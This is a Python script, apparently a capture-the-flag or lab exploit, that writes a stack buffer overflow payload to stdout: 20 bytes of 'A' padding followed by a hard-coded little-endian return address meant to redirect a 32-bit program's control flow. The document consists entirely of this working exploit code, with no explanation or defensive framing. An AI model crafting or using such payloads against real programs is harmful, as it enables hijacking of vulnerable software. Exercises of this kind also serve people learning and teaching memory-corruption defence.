# payload.py
import sys
payload = b''
payload += b'A' * 20
payload += b'\x92\x91\x04\x08'
sys.stdout.buffer.write(payload)
print()